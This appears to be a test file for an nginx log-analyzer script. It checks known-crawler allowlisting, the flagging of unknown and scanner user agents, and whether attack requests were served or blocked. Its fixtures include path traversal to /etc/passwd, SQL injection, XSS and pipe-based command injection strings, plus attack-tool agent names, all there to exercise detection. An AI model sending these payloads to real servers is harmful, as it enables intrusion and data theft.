    proximic: 'Mozilla/5.0 (compatible; proximic; +https://www.comscore.com/Web-Crawler)',
    yacybot: 'yacybot (freeworld/global; amd64 Linux 7.3.3-1-default; java 24.0.2; Etc/en) https://yacy.net/bot.html',
    'meta-webindexer': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36 (compatible; meta-webindexer/1.1 (+https://developers.facebook.com/docs/sharing/webmasters/crawler))',
    elevenlabscrawler: 'Mozilla/5.0 (compatible; ElevenlabsCrawler/1.0; +https://elevenlabs.io/docs/bots)',
    facebookexternalhit: 'facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)',
    serankingbacklinksbot: 'Mozilla/5.0 (compatible; SERankingBacklinksBot/1.0; +https://seranking.com/backlinks-crawler)',
    siteauditbot: 'Mozilla/5.0 (iPhone; CPU iPhone OS 6_0 like Mac OS X) AppleWebKit/536.26 (KHTML, like Gecko) Version/6.0 Mobile/10A5376e Safari/8536.25 (compatible; SiteAuditBot/0.97; +http://www.semrush.com/bot.html)',
    seznambot: 'Mozilla/5.0 (compatible; SeznamBot/4.0; +https://o-seznam.cz/napoveda/vyhledavani/en/seznambot-crawler/)',
    genomecrawler: 'Mozilla/5.0 (compatible; GenomeCrawlerd/1.0; +https://www.nokia.com/genomecrawler)',
    sirdatabot: 'SirdataBot (+https://semantic-api.docs.sirdata.net/contextual-api/contextual-api/introduction)',
    nikybot: 'NikyBot/0.1 (prototipo NikySearch; +https://nikysearch.it/nikybot.html)',
    'agentwebmap-bot': 'agentwebmap-bot/0.2 (+https://agentwebmap.com)',
    unfragilebot: 'UnfragileBot/1.0 (+https://unfragile.ai/bot; AI infrastructure search index)',
    reflectionbot: 'Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; Reflectionbot/1.0; +https://reflection.ai/bot) Chrome/151.0.0.0 Safari/537.36',
    'clueweb-crawler': 'ClueWeb-Crawler/1.0 (+https://boston.lti.cs.cmu.edu/CMU-ClueWeb-Crawler/; mailto:cmu-clueweb-crawler@andrew.cmu.edu)',
    barkrowler: 'Mozilla/5.0 (compatible; Barkrowler/0.9; +https://babbar.tech/crawler)',
    'ibou-search': 'Mozilla/5.0 (compatible; ibou-search/2.0; +https://ibou.com/crawlers.html)',
    coccocbot: 'Mozilla/5.0 (compatible; coccocbot-web/1.0; +http://help.coccoc.com/searchengine)',
    ias_crawler: 'IAS Crawler (ias_crawler; http://integralads.com/site-indexing-policy/)',
    internetarchivebot: 'IABot/2.0 (+https://meta.wikimedia.org/wiki/InternetArchiveBot/FAQ_for_sysadmins) (Checking if link from Wikipedia is broken and needs removal)',
    chainofsalebot: 'chainofsalebot/0.1 (+https://chainofsale.com/crawler/)',
    duckassistbot: 'DuckAssistBot/1.2; (+http://duckduckgo.com/duckassistbot.html)',
    basisadstxtcrawler: 'Mozilla/5.0 (compatible; BasisAdsTxtCrawler/2.0; +https://basis.com)',
    criteobot: 'CriteoBot/0.1 (+https://www.criteo.com/criteo-crawler/)',
    qwantbot: 'Mozilla/5.0 (compatible; Qwantbot/1.0; +https://help.qwant.com/bot/)',
    kakaobot: 'Mozilla/5.0 (compatible; KakaoBot/1.0; +https://cs.kakao.com/helps_html/1073213012)',
    'mwmbl-crawler': 'mwmbl-crawler/2.0.8 (https://github.com/mwmbl/mwmbl/)',
    dataforseobot: 'Mozilla/5.0 (compatible; DataForSeoBot/1.0; +https://dataforseo.com/dataforseo-bot)',
    yandexrenderresourcesbot: 'Mozilla/5.0 (compatible; YandexRenderResourcesBot/1.0; +http://yandex.com/bots) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36',
    velenpublicwebcrawler: 'Mozilla/5.0 (compatible; VelenPublicWebCrawler/1.0; +https://velen.io)',
    kosiceeventsbot: 'KosiceEventsBot/0.1 (+https://github.com/david-vendel/events)',
    'azureai-searchbot': 'Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; AzureAI-SearchBot/1.0;',
    fowlguardbot: 'Mozilla/5.0 (compatible; FowlguardBot/1.0; +https://fowlguard.com/bot)',
    corexresearchbot: 'CorexResearchBot/0.1 (Corex news collection; robots.txt respected; polite pace; +mailto:office@mpconsulting.au)',
    findlingbot: 'FindlingBot/0.1 (+https://suche.3xd.eu/bot.html)',
    pathfinderspider: 'PathfinderSpider/devel (+https://github.com/AuditAds/pathfinder)',
    threadsearch: 'threadsearch/0.1 (+https://threadsearch.app/crawler)',
    viralpurplecowbot: 'ViralPurpleCowBot/0.1 (+https://viralpurplecow.com/bot/)',
    sofyabot: 'SofyaBot/1.0 (+https://sofya.co/bot)',
    magnumbot: 'MagnumBot/1.0 (+https://hellomagnum.com; ari@hellomagnum.com)',
    apcosysbot: 'ApcosysBot/1.0 (+https://apcosys.net)',
    webxtrendbot: 'Mozilla/5.0 (compatible; webXtrendBot/1.1; +https://webxtrend.com/crawler)',
    'amazon-advertising-ad-standards-bot': 'Amazon-Advertising-ad-standards-bot/1.0',
    'ant-html': 'Mozilla/5.0 (compatible; ant-html/1.0; +https://kuaishou.com/bot)',
    saferinstitutebot: 'SaferInstituteBot/0.1 (+https://safer-institute.vercel.app/about)',
    surdotlybot: 'Mozilla/5.0 (compatible; SurdotlyBot/1.0; +http://sur.ly/bot.html)',
    desearchbot: 'Mozilla/5.0 (compatible; DesearchBot/1.0; +https://www.desearch.ai/crawler)',
    ezoicbot: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.85 Safari/537.36 (compatible; EzoicBot-IntegrationCheck)',
    woxabot: 'WOXABot/1.0 (+https://woxa.com/bot; polite-niche-crawler)',
    arnorbot: 'ArnorBot/0.1 (+https://dealright.ai/bot)',
    zoominfobot: 'ZoominfoBot (zoominfobot at zoominfo dot com)',
    'adsbot-google': 'AdsBot-Google (+http://www.google.com/adsbot.html)',
    'hostio-bot': 'hostio-bot/0.1 (+https://github.com/airyland/host.io; contact=bot-owner@example.test)',
    trainingdatafoundationbot: 'TrainingDataFoundationBot/1.0 (+https://huggingface.co/datasets/Battam/training-data-foundation/discussions; page metadata for an index of public files, no page body kept)',
    elevenlabsdatasetresearch: 'ElevenLabsDatasetResearch/1.0 (https://elevenlabs.io; one request per second) python-requests/2.34.2',
    googleother: 'Mozilla/5.0 (Linux; Android 6.0.1; Nexus 5X Build/MMB29P) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.8127.88 Mobile Safari/537.36 (compatible; GoogleOther)',
    linkedinbot: 'LinkedInBot/1.0 (compatible; Mozilla/5.0; Apache-HttpClient +http://www.linkedin.com)',
    irishwebdiscoveryengine: 'IrishWebDiscoveryEngine/2.0 (+https://eyetel.ie/bot)',
    youbot: 'Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; YouBot/1.0; +https://docs.you.com/youbot; env:prod) Chrome/142.0.0.0 Safari/537.36',
    mindfulbot: 'Mozilla/5.0 (compatible; MindfulBot/0.2; +https://api.mindfulbrowser.com/bot)',
    'inetdex-bot': 'Mozilla/5.0 (compatible; INETDEX-BOT/2.0; +https://inetdex.com/bot.html)',
    bertinabot: 'Mozilla/5.0 (compatible; BertinaBot/1.0; +https://search.bertina.ir/bot)',
    freeserpaibot: 'Mozilla/5.0 (compatible; FreeSerpAIBot/1.0; +https://freeserp.ai)',
    halobot: 'Mozilla/5.0 (compatible; HaloBot/1.0; +https://halomelette.com/)',
    'epochal-search': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36 (compatible; Epochal-Search/1.0; +https://crawler.epochal.com)',
    spiderling: 'Mozilla/5.0 (compatible; SpiderLing; +https://www.sketchengine.eu/crawler/)',
    bravebot: 'Bravebot/1.0 (+https://search.brave.com/help/brave-search-crawler)',
    yisouspider: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Safari/537.36 YisouSpider/5.0',
    checkmarknetwork: 'CheckMarkNetwork/1.0 (+http://www.checkmarknetwork.com/spider.html)',
    jambot: 'Mozilla/5.0 (compatible; Jambot/1.0.0; +https://jambot.com/webmaster.html; crawler@jambot.com)',
    adnimationbot: 'Mozilla/5.0 (compatible; AdnimationBot/1.0; ads.txt and app-ads.txt verification; +https://adncdn.net/bot; support@adnimation.com)',
    cartographerbot: 'Mozilla/5.0 (compatible; CartographerBot/1.0; +https://cartographer.so/bot)',
    mcpherebot: 'MCPHereBot/1.0 (+https://github.com/MoizAhmedd/mcp-here)',
    kyprosabot: 'Mozilla/5.0 (compatible; KyprosaBot/1.0; +https://crawl.kyprosa.com)',
    seojuice: 'Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; SEOJuice-SearchBot/1.0; +https://seojuice.io/bot',
    boldwinadstxtbot: 'Mozilla/5.0 (compatible; BoldwinAdsTxtBot/2.0; +https://bold-win.com)',
    trendictionbot: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; trendictionbot0.5.0; trendiction search; http://www.trendiction.de/bot; please let us know of any problems; web at trendiction.com) Gecko/20100101 Firefox/125.0',
    mirendilbot: 'MirendilBot/1.0 (+https://crawler.mirendil.dev/bot)',
    tokenfoundrybot: 'TokenFoundryBot/1.0 (TFBot@service.alibaba.com)',
    // Slack's image proxy has no bot word in its name; it reaches the generic filter only through `robots` in its info URL.
    'slack-imgproxy': 'Slack-ImgProxy (+https://api.slack.com/robots)',
    siteindicesbot: 'Mozilla/5.0 (compatible; SiteIndicesBot/1.0; +https://www.siteindices.com/bot)',
    experimentalsearchbot: 'Mozilla/5.0 (compatible; ExperimentalSearchBot/0.1; +https://cachy.space/bot)',
    conarebot: 'ConareBot/1.0 (+https://docs.conare.ai/web)',
    twitterbot: 'Twitterbot/1.0',
  };
  // Hostile or unrecognised agents that must stay in the report, one request each.
  const UNKNOWN = [
    'EvilScraperBot/3.0',
    'nikto/2.5.0',
    'sqlmap/1.7',
    'havij/1.17',
    'Acunetix-Product',
    'Mozilla/5.0 (compatible; PortScanner/1.0)',
    'Mozilla/5.0 (compatible; SomeNewCrawler/1.0)',
    'Hello from Palo Alto Networks, find out more about our scans in https://docs-cortex.paloaltonetworks.com/r/1/Cortex-Xpanse/Scanning-activity',
    'Mozilla/5.0 (compatible; WP-Safe-Scanner/1.0)',
  ];

  // Scanners and unknowns that stay listed, dated per entry. Kept out of UNKNOWN because the report shows
  // only the top 10 rows and UNKNOWN already fills them.
  const STAY_LISTED = [
    'Mozilla/5.0 (compatible; Taktikal-Scanner/5.0; +https://taktikal.next.fasttvltd.com/bot)',
    'research-scanner (+https://github.com/Deckris/favicon-internet-scanner)',
    'KauaiBot runid=dev-test',
    'h9p3r.fr bot',
    // 27 November 2026: a bare IP as the info URL and a name that says nothing about an owner, so unknown rather than a known crawler.
    'Mozilla/5.0 (compatible; StyxSearchBot/0.2; +http://35.90.213.25/)',
    'Lightpanda/1.0 internal-testing-crawler',
    // 28 November 2026: a scanner by name (kx360-lane-a-widescan asked for /graphql), and an agent with no owner page.
    // fresh-domain-watch names only a mailto opt-out address, so it stays listed.
    'Mozilla/5.0 (compatible; kx360-lane-a-widescan/1.0)',
    // 29 November 2026: no owner page (WebCrawler, OKX-dolphin-crawler), or a scanner by name (OrionScan).
    'Mozilla/5.0 (compatible; WebCrawler/1.0)',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Safari/537.36 OKX-dolphin-crawler',
    'Mozilla/5.0 (compatible; OrionScan/1.0)',
    'Mozilla/5.0 (compatible; fresh-domain-watch/1.0; +mailto:crawler-optout-8fcf75@euploading.com; opt-out: email UNSUB CRAWLER yourdomain.com)',
    // 1 December 2026: SecureAIBot names only a domain (secureai.one), no info page, and a web search finds no owner, so unknown.
    'Mozilla/5.0 (compatible; SecureAIBot/0.1; search index for secureai.one)',
    // 16 December 2026: no owner or info URL (readylist-scrapper, keys-so-bot), so unknown.
    'readylist-scrapper/0.1 (company-site crawler; obeys robots.txt)',
    'Mozilla/5.0 (keys-so-bot)',
    // 3 December 2026: researchbot is a generic name with only a small site as owner and PlumBot names only `+staging`.
    // (TestUserAgent, which may be the owner's own test, the Safari 8 `(Gort)`, QIHU 360EE and python-httpx agents have no
    // bot word and only reach the report through /robots.txt, so they are not pinned here.)
    'researchbot/0.1 (+https://www.datainsights.nl/research/)',
    'PlumBot/0.1 (+staging)',
    // 4 December 2026: quillbot.com is a bare domain with no info page and no documented crawler name, so unknown.
    'quillbot.com',
    // 6 December 2026: LinkResearchBot gives no owner or info page (only "polite crawler") and asked for /submissions and
    // /write-an-article-for-our-site, i.e. link-building outreach, so unknown.
    'Mozilla/5.0 (compatible; LinkResearchBot/1.0; polite crawler, honours robots.txt, 1 req/s per site)',
    // 7 December 2026: visionheight.com/scan is a scanner by name. 360Spider arrives as a browser string with a stray
    // `User-Agent:` prefix, and its addresses (180.153.236.x) have no reverse DNS, so nothing confirms it is Qihoo's crawler: unknown.
    // (Browser-looking agents with no bot word reach the report only through the request line, so they are not pinned here.)
    'visionheight.com/scan Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Chrome/126.0.0.0 Safari/537.36',
    'User-Agent:Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36 Edg/140.0.0.0; 360Spider',
    // 9 December 2026: HeyFeedBot has an info URL but no documented owner (a web search finds none), dead-link-checker's
    // URL is a private Tencent git host (git.woa.com) with no public page, and VortexBot's info URL is the placeholder
    // example.com. All three are unknown.
    'Mozilla/5.0 (compatible; HeyFeedBot/1.0; +https://www.heyfeed.ai/bot)',
    'Mozilla/5.0 (compatible; dead-link-checker/0.1; +https://git.woa.com/web_search/spider/fetcher/databus/agent-browser)',
    'VortexBot/1.0 (+https://example.com/vortexbot)',
    // 10 December 2026: FlowIQLabsBot has an info URL, but it is named scanning-info and the agent carries `scan`, so the
    // scan rule always lists it. research-scan names itself a scanner and gives no owner.
    'Mozilla/5.0 (compatible; FlowIQLabsBot/1.0; +https://flowiq-labs.com/scanning-info)',
    'Mozilla/5.0 (compatible; research-scan/1.0)',
    // 14 December 2026: RecordedFuture Global Inventory Crawler gives no owner page or info URL (its name suggests an
    // attack-surface inventory crawler, and a web search finds no crawler page), so unknown. research-scanner is already pinned above.
    'RecordedFuture Global Inventory Crawler',
    // 19 December 2026: GenericWebCrawler gives no owner or info URL (220 requests from Google Cloud addresses, API and asset paths), so unknown.
    // WeberBot's info URL is the placeholder example.org/scan and it gives no owner, so it is unknown and stays listed.
    'GenericWebCrawler/1.0',
    'WeberBot/0.1 (+https://example.org/scan)',
    // 26 December 2026: OpenAgentRankBot's owner could not be confirmed (a web search finds none and its site was not
    // readable), so unknown. domains-distillery (Validus AI) is a security vendor's domain classifier, run from
    // a scan-egress host, so it stays listed as a scanning service. (reddict-research has no bot word and only reaches
    // the report through /robots.txt, so it is not pinned here.)
    'OpenAgentRankBot/0.1 (+https://openagentrank.com; opt-out form https://openagentrank.contact-53a.workers.dev/)',
    'Mozilla/5.0 (compatible; domains-distillery/1.0; +https://crawler.validus.ai)',
  ];

  // Agents with no `bot`, `crawler` or `spider` in them whose name or info URL says `scan`: only the `scan` rule lists them.
  // Kept out of UNKNOWN because the report shows only the top 10 rows.
  const SCAN_AGENTS = [
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36 ModatScanner/1.2 (+https://modat.io/)',
    'SkillScan/1.0',
    'Mozilla/5.0 (compatible; InternetData.io/1.0; +https://internetdata.io/scan)',
  ];

  const agentRows = (run: Run) => {
    const start = run.stdout.indexOf('Suspicious User Agents:');
    expect(start).toBeGreaterThan(-1);
    const end = run.stdout.indexOf('━', start);
    expect(end).toBeGreaterThan(start);
    return run.stdout.slice(start, end).match(/^ {2}\d+ - .*$/gm) ?? [];
  };
  const requests = (agents: string[]) => agents.map((userAgent) => nginxLine('/', { userAgent }));

  it('lists every KNOWN_BOT_REGEX entry in this table, and no other', () => {
    const script = readFileSync(path.join(scriptsDir, 'log-analyzer.sh'), 'utf8');
    const regex = /^KNOWN_BOT_REGEX='([^']+)'$/m.exec(script)?.[1] ?? '';
    expect(Object.keys(KNOWN_BOTS).sort()).toEqual(regex.split('|').sort());
  });

  it.each(Object.entries(KNOWN_BOTS))('skips %s', (_name, userAgent) => {
    const report = runAnalyzer(sandbox(), requests([userAgent]));
    expect(agentRows(report)).toEqual([]);
  });

  it('skips facebookexternalhit when the request line, not its User-Agent, trips the generic filter', () => {
    const line = nginxLine('/robots.txt', { userAgent: KNOWN_BOTS.facebookexternalhit });
    expect(agentRows(runAnalyzer(sandbox(), [line]))).toEqual([]);
  });

  it('skips googleother when the request line, not its User-Agent, trips the generic filter', () => {
    const line = nginxLine('/robots.txt', { userAgent: KNOWN_BOTS.googleother });
    expect(agentRows(runAnalyzer(sandbox(), [line]))).toEqual([]);
  });

  it('skips elevenlabsdatasetresearch when the request line, not its User-Agent, trips the generic filter', () => {
    const line = nginxLine('/robots.txt', { userAgent: KNOWN_BOTS.elevenlabsdatasetresearch });
    expect(agentRows(runAnalyzer(sandbox(), [line]))).toEqual([]);
  });

  it.each([
    ['lower case', (agent: string) => agent.toLowerCase()],
    ['upper case', (agent: string) => agent.toUpperCase()],
  ])('skips known bots written in %s', (_name, transform) => {
    const agents = Object.values(KNOWN_BOTS).map(transform);
    expect(agentRows(runAnalyzer(sandbox(), requests(agents)))).toEqual([]);
  });

  it('still reports unknown bots, crawlers and attack tools, most frequent first', () => {
    const rows = agentRows(runAnalyzer(sandbox(), requests([...Object.values(KNOWN_BOTS), ...UNKNOWN, UNKNOWN[0]])));
    expect(rows[0]).toBe('  2 - EvilScraperBot/3.0');
    // Agents seen once are listed in no guaranteed order.
    expect(rows.slice(1).sort()).toEqual(UNKNOWN.slice(1).map((agent) => `  1 - ${agent}`).sort());
  });

  it.each(STAY_LISTED)('keeps listing %s', (userAgent) => {
    expect(agentRows(runAnalyzer(sandbox(), requests([userAgent])))).toEqual([`  1 - ${userAgent}`]);
  });

  it.each(SCAN_AGENTS)('lists a crawler-like agent that says scan: %s', (userAgent) => {
    expect(agentRows(runAnalyzer(sandbox(), requests([userAgent])))).toEqual([`  1 - ${userAgent}`]);
  });

  it.each([
    'sqlmap/1.7 (compatible; Googlebot/2.1)',
    'Nikto/2.5 Mozilla/5.0 bingbot/2.0',
    'acunetix-scan; GPTBot/1.4',
    'Mozilla/5.0 (compatible; PortScanner/1.0; +http://www.google.com/bot.html) Googlebot/2.1',
    'SQLMAP/1.7 GOOGLEBOT',
    'Hello from Palo Alto Networks, find out more about our scans in https://docs-cortex.paloaltonetworks.com/r/1/Cortex-Xpanse/Scanning-activity Googlebot/2.1',
    'Mozilla/5.0 (compatible; WP-Safe-Scanner/1.0; SemrushBot/7)',
    'SkillScan/1.0 (compatible; Googlebot/2.1)',
    'Mozilla/5.0 (X11; Linux x86_64) Chrome/140.0.0.0 Safari/537.36 ModatScanner/1.2 (+https://modat.io/) SpiderLing',
    'visionheight.com/scan Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Chrome/126.0.0.0 Safari/537.36 FreeSerpAIBot/1.0',
    'Mozilla/5.0 (compatible; FlowIQLabsBot/1.0; +https://flowiq-labs.com/scanning-info) Reflectionbot/1.0',
    'Mozilla/5.0 (X11; Linux x86_64) Chrome/140.0.0.0 Safari/537.36 ModatScanner/1.2 (+https://modat.io/) AdnimationBot/1.0',
    'research-scanner (+https://github.com/Deckris/favicon-internet-scanner) KyprosaBot/1.0 SEOJuice-SearchBot/1.0',
  ])('reports an attack tool that also names a known bot: %s', (userAgent) => {
    expect(agentRows(runAnalyzer(sandbox(), requests([userAgent])))).toEqual([`  1 - ${userAgent}`]);
  });

  it('lists the agent of a request whose URL or referrer carries a hostile keyword, as it did before', () => {
    const lines = [
      nginxLine('/x?probe=sqlmap', { userAgent: 'Mozilla/5.0 (X11; Linux x86_64)' }),
      nginxLine('/', { userAgent: 'Mozilla/5.0 (X11; Linux x86_64)', referrer: 'https://example.test/crawler' }),
    ];
    expect(agentRows(runAnalyzer(sandbox(), lines))).toEqual(['  2 - Mozilla/5.0 (X11; Linux x86_64)']);
  });

  it('does not let a known bot name in the URL or referrer hide another agent', () => {
    const lines = [
      nginxLine('/x?via=googlebot', { userAgent: 'EvilScraperBot/3.0' }),
      nginxLine('/', { userAgent: 'EvilScraperBot/3.0', referrer: 'https://example.test/gptbot' }),
    ];
    expect(agentRows(runAnalyzer(sandbox(), lines))).toEqual(['  2 - EvilScraperBot/3.0']);
  });

  it.runIf(hasJq)('reports the same agents in the JSON report', () => {
    const json = JSON.parse(
      runAnalyzer(sandbox(), requests([...Object.values(KNOWN_BOTS), ...UNKNOWN, UNKNOWN[0]]), ['--format', 'json']).stdout,
    );
    expect(json.suspiciousUserAgents[0]).toEqual({ count: 2, agent: 'EvilScraperBot/3.0' });
    expect(json.suspiciousUserAgents.slice(1).sort((a: { agent: string }, b: { agent: string }) => a.agent.localeCompare(b.agent))).toEqual(
      UNKNOWN.slice(1).map((agent) => ({ count: 1, agent })).sort((a, b) => a.agent.localeCompare(b.agent)),
    );
  });

  it.runIf(hasJq)('gives an empty list in the JSON report when only known bots visit', () => {
    const json = JSON.parse(runAnalyzer(sandbox(), requests(Object.values(KNOWN_BOTS)), ['--format', 'json']).stdout);
    expect(json.suspiciousUserAgents).toEqual([]);
  });
});

describe('log-analyzer.sh blocked versus served attack attempts', () => {
  const TRAVERSAL = '/..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd';
  const SERVED_NOTE = 'Answered with 2xx/3xx (not blocked, review these)';
  const BLOCKED_NOTE = 'None answered with 2xx/3xx';

  it('says none was answered with 2xx/3xx when nginx refused them all', () => {
    const lines = [nginxLine(TRAVERSAL, { status: 400 }), nginxLine(TRAVERSAL, { status: 400 }), ...ORDINARY_TRAFFIC];
    const report = runAnalyzer(sandbox(), lines);
    expect(traversalSection(report)).toContain('Detected 2 potential path traversal attempts');
    expect(traversalSection(report)).toContain(BLOCKED_NOTE);
    expect(traversalSection(report)).not.toContain(SERVED_NOTE);
    expect(report.summary).toContain(BLOCKED_NOTE);
    expect(report.summary).not.toContain(SERVED_NOTE);
  });

  it('counts a 2xx and a 3xx answer as served, but not a 4xx or 5xx (a 5xx still shows in the 5xx section)', () => {
    const lines = [nginxLine(TRAVERSAL, { status: 200 }), nginxLine(`${TRAVERSAL}x`, { status: 301 }), nginxLine(TRAVERSAL, { status: 400 }), nginxLine(TRAVERSAL, { status: 404 }), nginxLine(TRAVERSAL, { status: 500 })];
    const report = runAnalyzer(sandbox(), lines);
    const section = traversalSection(report);
    expect(section).toContain('Detected 5 potential path traversal attempts');
    expect(section).toContain(`${SERVED_NOTE}: 2\n`);
    expect(section).toContain(`    200 203.0.113.7 GET ${TRAVERSAL} HTTP/1.1\n`);
    expect(section).toContain(`    301 203.0.113.7 GET ${TRAVERSAL}x HTTP/1.1\n`);
    expect(section).not.toContain(BLOCKED_NOTE);
    expect(report.summary).toContain(`${SERVED_NOTE}: 2\n`);
    expect(report.summary).toContain(totalAttacks(5));
  });

  it('lists a served request in the text report even when it is not among the sample lines', () => {
    const blocked = Array.from({ length: 5 }, (_, i) => nginxLine(`${TRAVERSAL}${i}`, { status: 400, ip: '198.51.100.1' }));
    const served = nginxLine(`${TRAVERSAL}${'a'.repeat(200)}`, { status: 200, ip: '198.51.100.2' });
    const section = traversalSection(runAnalyzer(sandbox(), [...blocked, served]));
    expect(sampleLines(section, '198.51.100.2')).toEqual([]);
    expect(section).toContain(`    200 198.51.100.2 GET ${TRAVERSAL}${'a'.repeat(100 - TRAVERSAL.length - 4)}\n`);
  });

  it('judges each category on its own', () => {
    const lines = [nginxLine(TRAVERSAL, { status: 400 }), nginxLine('/x?q=<script>alert(1)</script>', { status: 200 })];
    const report = runAnalyzer(sandbox(), lines);
    expect(traversalSection(report)).toContain(BLOCKED_NOTE);
    expect(xssSection(report)).toContain(`${SERVED_NOTE}: 1\n`);
    expect(report.summary).toContain(`${SERVED_NOTE}: 1\n`);
  });

  it('covers the SQL and command injection sections too', () => {
    const sql = nginxLine('/x?id=1%20union%20select%201', { status: 200 });
    const command = nginxLine('/x?f=a|cat+/etc/hosts', { status: 403 });
    const report = runAnalyzer(sandbox(), [sql, command]);
    expect(sqlSection(report)).toContain(`${SERVED_NOTE}: 1\n`);
    expect(commandSection(report)).toContain(BLOCKED_NOTE);
  });

  it('counts every served request but lists and samples only five', () => {
    const lines = Array.from({ length: 8 }, (_, i) => nginxLine(`${TRAVERSAL}${i}`, { status: 200 }));
    const report = runAnalyzer(sandbox(), lines);
    const section = traversalSection(report);
    expect(section).toContain(`${SERVED_NOTE}: 8\n`);
    expect(section.match(/^ {4}200 203\.0\.113\.7 GET /gm)).toHaveLength(5);
    expect(report.summary).toContain(`${SERVED_NOTE}: 8\n`);
    if (hasJq) {
      const json = JSON.parse(runAnalyzer(sandbox(), lines, ['--format', 'json']).stdout);
      expect(json.securityFindings[0]).toMatchObject({ count: 8, served: 8 });
      expect(json.securityFindings[0].servedSamples).toHaveLength(5);
    }
  });

  it('counts a request in two categories once in the total and once in each category', () => {
    const both = nginxLine('/x?f=../../etc/passwd|cat /etc/hosts', { status: 200 });
    const report = runAnalyzer(sandbox(), [both]);
    expect(traversalSection(report)).toContain(`${SERVED_NOTE}: 1\n`);
    expect(commandSection(report)).toContain(`${SERVED_NOTE}: 1\n`);
    expect(report.summary).toContain(`${SERVED_NOTE}: 1\n`);
    if (hasJq) {
      const json = JSON.parse(runAnalyzer(sandbox(), [both], ['--format', 'json']).stdout);
      expect(json.summary).toMatchObject({ totalAttackAttempts: 1, servedAttackAttempts: 1 });
      expect(json.securityFindings.map((f: { served: number }) => f.served)).toEqual([1, 1]);
    }
  });

  it("ignores another day's served request when today's attempts were blocked", () => {
    const lines = [nginxLine(TRAVERSAL, { status: 200, date: YESTERDAY }), nginxLine(TRAVERSAL, { status: 400 })];
    const report = runAnalyzer(sandbox(), lines);
    expect(traversalSection(report)).toContain(BLOCKED_NOTE);
    expect(report.summary).toContain(BLOCKED_NOTE);
    expect(report.summary).not.toContain(SERVED_NOTE);
  });

  it.each([
    [199, false],
    [200, true],
    [299, true],
    [399, true],
    [400, false],
    [444, false],
    [499, false],
    [500, false],
    [600, false],
  ])('treats status %i as served: %s', (status, served) => {
    const report = runAnalyzer(sandbox(), [nginxLine(TRAVERSAL, { status })]);
    expect(traversalSection(report)).toContain(served ? `${SERVED_NOTE}: 1\n` : BLOCKED_NOTE);
  });

  it('lists a served request and its JSON for SQL injection, XSS and command injection', () => {
    const sql = nginxLine('/x?id=1%20union%20select%201', { status: 200 });
    const xss = nginxLine('/x?q=<script>alert(1)</script>', { status: 302 });
    const command = nginxLine('/x?f=a|cat+/etc/hosts', { status: 200 });
    const report = runAnalyzer(sandbox(), [sql, xss, command]);
    expect(sqlSection(report)).toContain('    200 203.0.113.7 GET /x?id=1%20union%20select%201 HTTP/1.1\n');
    expect(xssSection(report)).toContain('    302 203.0.113.7 GET /x?q=<script>alert(1)</script> HTTP/1.1\n');
    expect(commandSection(report)).toContain('    200 203.0.113.7 GET /x?f=a|cat+/etc/hosts HTTP/1.1\n');
    if (hasJq) {
      const json = JSON.parse(runAnalyzer(sandbox(), [sql, xss, command], ['--format', 'json']).stdout);
      const byCategory = Object.fromEntries(json.securityFindings.map((f: { category: string }) => [f.category, f]));
      expect(byCategory['SQL Injection']).toMatchObject({ served: 1, servedSamples: [sql] });
      expect(byCategory['Cross-Site Scripting (XSS)']).toMatchObject({ served: 1, servedSamples: [xss] });
      expect(byCategory['Command Injection']).toMatchObject({ served: 1, servedSamples: [command] });
      expect(json.summary.servedAttackAttempts).toBe(3);
    }
  });

  it('prints no verdict when there are no attempts', () => {
    const report = runAnalyzer(sandbox(), ORDINARY_TRAFFIC);
    expect(report.stdout).not.toContain(SERVED_NOTE);
    expect(report.stdout).not.toContain(BLOCKED_NOTE);
  });

  it.runIf(hasJq)('adds served counts and samples to the JSON report', () => {
    const served = nginxLine(TRAVERSAL, { status: 200 });
    const lines = [served, nginxLine(TRAVERSAL, { status: 400 }), nginxLine('/x?q=<script>', { status: 400 })];
    const json = JSON.parse(runAnalyzer(sandbox(), lines, ['--format', 'json']).stdout);
    expect(json.summary.totalAttackAttempts).toBe(3);
    expect(json.summary.servedAttackAttempts).toBe(1);
    const byCategory = Object.fromEntries(json.securityFindings.map((f: { category: string }) => [f.category, f]));
    expect(byCategory['Path Traversal']).toMatchObject({ count: 2, served: 1, servedSamples: [served] });
    expect(byCategory['Cross-Site Scripting (XSS)']).toMatchObject({ count: 1, served: 0, servedSamples: [] });
  });

  it.runIf(hasJq)('reports zero served attempts in a clean JSON report', () => {
    const json = JSON.parse(runAnalyzer(sandbox(), ORDINARY_TRAFFIC, ['--format', 'json']).stdout);
    expect(json.summary.servedAttackAttempts).toBe(0);
  });
});

describe('log-analyzer.sh page views of the home and law pages', () => {
  it.runIf(hasJq)('counts GETs of / and /law/<slug or id> answered with 2xx or 304, crawlers left out', () => {
    const lines = [
      nginxLine('/'),
      nginxLine('/?utm_source=newsletter'),
      nginxLine('/', { status: 304 }),
      nginxLine('/law/murphys-law'),
      nginxLine('/law/725', { status: 304 }),
      nginxLine('/law/41?ref=share'),
